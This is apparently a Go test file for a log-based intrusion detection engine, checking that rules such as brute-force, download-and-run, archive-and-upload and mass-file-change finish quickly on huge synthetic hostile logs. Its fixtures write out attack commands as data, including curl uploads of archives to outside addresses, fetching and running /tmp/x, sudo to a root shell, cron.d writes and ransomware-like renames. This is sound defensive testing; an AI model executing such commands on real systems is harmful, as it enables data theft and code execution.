package detect

import (
	"fmt"
	"os"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
	"github.com/Vasant18/inquest/graph"
)

// hostile builds a log shaped to make a rule slow: very many events of every
// kind, on one host, sharing a few process IDs, inside one hour. It is what an
// attacker who can write log lines could send.
func hostile(n int) []event.Event {
	var evs []event.Event
	add := func(i int, kind event.Kind, e event.Event) {
		e.ID = fmt.Sprintf("h%07d", len(evs))
		e.Kind, e.Host, e.Source = kind, "web1", "stress"
		e.Time = t0.Add(h(30) + time.Duration(i)*time.Hour/time.Duration(n+1))
		if e.PID == 0 {
			e.PID = 1 + i%5
		}
		evs = append(evs, e)
	}
	for i := 0; i < n; i++ {
		prog := []string{"/bin/tar", "/usr/bin/curl", "/bin/bash", "/tmp/a", "/usr/bin/sudo", "/usr/bin/wget"}[i%6]
		add(i, event.Exec, event.Event{Exe: prog, Cmd: fmt.Sprintf("%s -T /tmp/a%d.tgz https://203.0.113.%d/x", prog, i%50, i%250), PPID: 1 + i%7})
		add(i, event.FileRead, event.Event{Path: fmt.Sprintf("/srv/f%d", i)})
		add(i, event.FileCreate, event.Event{Path: fmt.Sprintf("/tmp/a%d.tgz", i%50)})
		add(i, event.FileWrite, event.Event{Path: fmt.Sprintf("/etc/cron.d/x%d", i%20)})
		add(i, event.FileRename, event.Event{Path: fmt.Sprintf("/srv/f%d", i), NewPath: fmt.Sprintf("/srv/f%d.locked", i)})
		add(i, event.FileDelete, event.Event{Path: fmt.Sprintf("/srv/g%d", i)})
		add(i, event.FileChmod, event.Event{Path: fmt.Sprintf("/tmp/a%d", i%50), Attrs: kv{"mode": "0755"}})
		add(i, event.NetConn, event.Event{DstIP: fmt.Sprintf("203.0.113.%d", i%250), DstPort: 443, BytesOut: 1 << 20})
		add(i, event.AuthFail, event.Event{User: "root", SrcIP: fmt.Sprintf("198.51.100.%d", i%250), Attrs: kv{"service": "sshd"}})
		add(i, event.AuthOK, event.Event{User: "deploy", SrcIP: fmt.Sprintf("198.51.100.%d", i%250), Attrs: kv{"service": "sshd"}})
		add(i, event.SessionOpen, event.Event{User: "deploy", UID: "1001", Attrs: kv{"ses": fmt.Sprint(i % 100)}})
		add(i, event.Sudo, event.Event{AUID: "deploy", User: "root", Cmd: "/bin/bash", Outcome: "success"})
		add(i, event.DNSQuery, event.Event{Domain: fmt.Sprintf("x%d.example.net", i%300), Answers: []string{"203.0.113.9"}})
	}
	event.Sort(evs)
	return evs
}

func newStressRun(evs []event.Event) *run {
	r := &run{cfg: Config{}.withDefaults(), g: graph.Build(evs, hosts), events: evs}
	r.prepare()
	return r
}

// TestEveryRuleIsBoundedOnAHostileLog gives each rule a log built to slow it,
// and asks that none take more than a few seconds.
func TestEveryRuleIsBoundedOnAHostileLog(t *testing.T) {
	n := 6000
	if testing.Short() {
		n = 2500
	}
	evs := hostile(n)
	start := time.Now()
	r := newStressRun(evs)
	t.Logf("%d events, graph and baseline %v", len(evs), time.Since(start).Round(time.Millisecond))
	limit := budget(3 * time.Second)
	if os.Getenv("INQUEST_SLOW_CHECKS") != "" {
		limit = time.Hour
	}
	for _, ru := range firstStage {
		t0 := time.Now()
		fs := ru.fn(r)
		d := time.Since(t0)
		t.Logf("%-24s %6d findings %v", ru.name, len(fs), d.Round(time.Millisecond))
		if d > limit {
			t.Errorf("%s took %v on %d events", ru.name, d, len(evs))
		}
	}
	t0 := time.Now()
	fs := Run(Input{Events: evs, Graph: r.g})
	t.Logf("all rules: %d findings %v", len(fs), time.Since(t0).Round(time.Millisecond))
	if d := time.Since(t0); d > 4*limit {
		t.Errorf("the whole run took %v", d)
	}
}

// hostileArchives makes k archiver runs that each qualify (twelve reads and an
// archive) and k uploader runs inside every one's window, all on one host.
func hostileArchives(k int) []event.Event {
	var evs []event.Event
	add := func(at time.Duration, kind event.Kind, e event.Event) {
		e.ID = fmt.Sprintf("a%07d", len(evs))
		e.Kind, e.Host, e.Source = kind, "web1", "stress"
		e.Time = t0.Add(h(30) + at)
		evs = append(evs, e)
	}
	for i := 0; i < k; i++ {
		at := time.Duration(i) * 20 * time.Millisecond
		pid := 10000 + i
		add(at, event.Exec, event.Event{PID: pid, Exe: "/bin/tar", Cmd: fmt.Sprintf("tar czf /tmp/c%d.tgz /srv", i)})
		for j := 0; j < 12; j++ {
			add(at+time.Duration(j+1)*time.Microsecond, event.FileRead, event.Event{PID: pid, Path: fmt.Sprintf("/srv/%d/%d", i, j)})
		}
		add(at+time.Second, event.FileCreate, event.Event{PID: pid, Path: fmt.Sprintf("/tmp/c%d.tgz", i)})
		add(at+2*time.Second, event.Exec, event.Event{PID: 90000 + i, Exe: "/usr/bin/curl", Cmd: fmt.Sprintf("curl -T /tmp/other%d.tgz https://203.0.113.9/in", i)})
	}
	event.Sort(evs)
	return evs
}

func TestArchiveAndUploadIsBoundedOnAHostileLog(t *testing.T) {
	k := 50000
	if testing.Short() {
		k = 10000
	}
	if v := os.Getenv("INQUEST_HOSTILE_K"); v != "" {
		fmt.Sscan(v, &k)
	}
	evs := hostileArchives(k)
	r := newStressRun(evs)
	start := time.Now()
	fs := r.archiveAndUpload()
	d := time.Since(start)
	t.Logf("%d events, %d findings, %v", len(evs), len(fs), d.Round(time.Millisecond))
	if d > budget(5*time.Second) {
		t.Fatalf("the rule took %v", d)
	}
	limited := false
	for _, f := range fs {
		limited = limited || f.Attrs["limited"] == "yes"
	}
	if !limited {
		t.Fatal("a log this large is cut, and the cut is reported")
	}
}

func timedRule(t *testing.T, evs []event.Event, rule func(*run) []Finding) ([]Finding, time.Duration) {
	t.Helper()
	r := newStressRun(evs)
	start := time.Now()
	fs := rule(r)
	return fs, time.Since(start)
}

// budget widens a time limit: four times for a machine that is busy, twelve when
// the race detector is on. The limits catch a rule that takes minutes where it
// should take a fraction of a second, not a slow afternoon.
func budget(d time.Duration) time.Duration {
	if raceOn {
		return 12 * d
	}
	return 4 * d
}

func scale(full, short int) int {
	if testing.Short() {
		return short
	}
	return full
}

// Many bursts of failed logins from one address spread over months, and a
// success from it every few seconds throughout: every burst is near many successes.
func TestBruteForceIsBoundedOnManyBurstsAndLogins(t *testing.T) {
	bursts := scale(15000, 3000)
	var evs []event.Event
	add := func(at time.Duration, kind event.Kind, e event.Event) {
		e.ID = fmt.Sprintf("b%07d", len(evs))
		e.Kind, e.Source, e.SrcIP = kind, "stress", "198.51.100.7"
		if e.Host == "" {
			e.Host = "web1"
		}
		e.Time = t0.Add(h(30) + at)
		e.Attrs = kv{"service": "sshd"}
		evs = append(evs, e)
	}
	for i := 0; i < bursts; i++ {
		at := time.Duration(i) * 11 * time.Minute
		for j := 0; j < 10; j++ {
			add(at+time.Duration(j)*time.Second, event.AuthFail, event.Event{User: "root"})
		}
		for j := 0; j < 12; j++ {
			add(at+time.Minute+time.Duration(j)*5*time.Second, event.AuthOK, event.Event{User: "deploy", Host: fmt.Sprintf("web%d", j%3+1)})
		}
	}
	fs, d := timedRule(t, evs, (*run).bruteForce)
	t.Logf("%d events, %d findings, %v", len(evs), len(fs), d.Round(time.Millisecond))
	if d > budget(3*time.Second) || len(fs) != 3*bursts {
		t.Fatalf("brute-force-then-login took %v and gave %d findings", d, len(fs))
	}
}

// Many downloads of one path long before, and many runs of it after the window.
func TestDownloadAndRunIsBoundedOnManyDownloads(t *testing.T) {
	n := scale(50000, 10000)
	var evs []event.Event
	add := func(at time.Duration, kind event.Kind, e event.Event) {
		e.ID = fmt.Sprintf("d%07d", len(evs))
		e.Kind, e.Host, e.Source = kind, "web1", "stress"
		e.Time = t0.Add(h(30) + at)
		evs = append(evs, e)
	}
	for i := 0; i < n; i++ {
		add(time.Duration(i)*time.Millisecond, event.Exec, event.Event{PID: 100 + i, Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/x https://203.0.113.9/x"})
	}
	for i := 0; i < n; i++ {
		add(2*time.Hour+time.Duration(i)*time.Millisecond, event.Exec, event.Event{PID: 100000 + i, Exe: "/tmp/x", Cmd: "/tmp/x"})
	}
	fs, d := timedRule(t, evs, (*run).downloadAndRun)
	t.Logf("%d events, %d findings, %v", len(evs), len(fs), d.Round(time.Millisecond))
	if d > budget(3*time.Second) || len(fs) != 0 {
		t.Fatalf("download-and-run took %v", d)
	}
}

// One program deleting files so densely that the threshold keeps flipping: the
// window holds 24,001 operations, nine in ten of them deletes, so the count of
// deletes crosses the 90% line every few operations, and each crossing starts
// another burst that spans the whole window.
func TestMassFileChangeIsBoundedWhenTheThresholdKeepsFlipping(t *testing.T) {
	n := scale(400000, 100000)
	var evs []event.Event
	for i := 0; i < n; i++ {
		kind := event.FileDelete
		if i%10 == 9 {
			kind = event.FileWrite
		}
		evs = append(evs, event.Event{ID: fmt.Sprintf("m%07d", i), Kind: kind, Host: "web1", Source: "stress", PID: 7, Exe: "/tmp/wipe",
			Path: fmt.Sprintf("/srv/f%d", i), Time: t0.Add(h(30) + time.Duration(i)*5*time.Millisecond)})
	}
	fs, d := timedRule(t, evs, (*run).massFileChange)
	t.Logf("%d events, %d findings, %v", len(evs), len(fs), d.Round(time.Millisecond))
	if d > budget(3*time.Second) {
		t.Fatalf("mass-file-change took %v", d)
	}
	limited := 0
	for _, f := range fs {
		if f.Attrs["limited"] == "yes" {
			limited++
		}
	}
	if len(fs) != 201 || limited != 1 {
		t.Fatalf("%d findings, %d cut notes: the first 200 bursts are reported and the cut is said", len(fs), limited)
	}
}
